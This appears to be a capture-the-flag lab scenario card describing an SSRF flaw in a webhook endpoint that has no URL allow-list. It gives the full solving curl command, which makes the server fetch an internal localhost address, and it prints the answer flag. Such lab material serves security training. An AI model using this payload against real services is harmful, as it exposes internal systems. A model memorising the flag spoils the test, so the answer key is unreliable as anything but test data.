# Scenario 081 — SSRF in webhook URL with no allow-list

**Port:** 8081 · **Difficulty:** easy · **Mode:** black-box · **Vuln:** SSRF-WEBHOOK

`curl 'http://localhost:8081/webhook?target=http://127.0.0.1:9000/flag'`.

## Flag
`FLAG{30b275a49549221f461634774b78c158}`
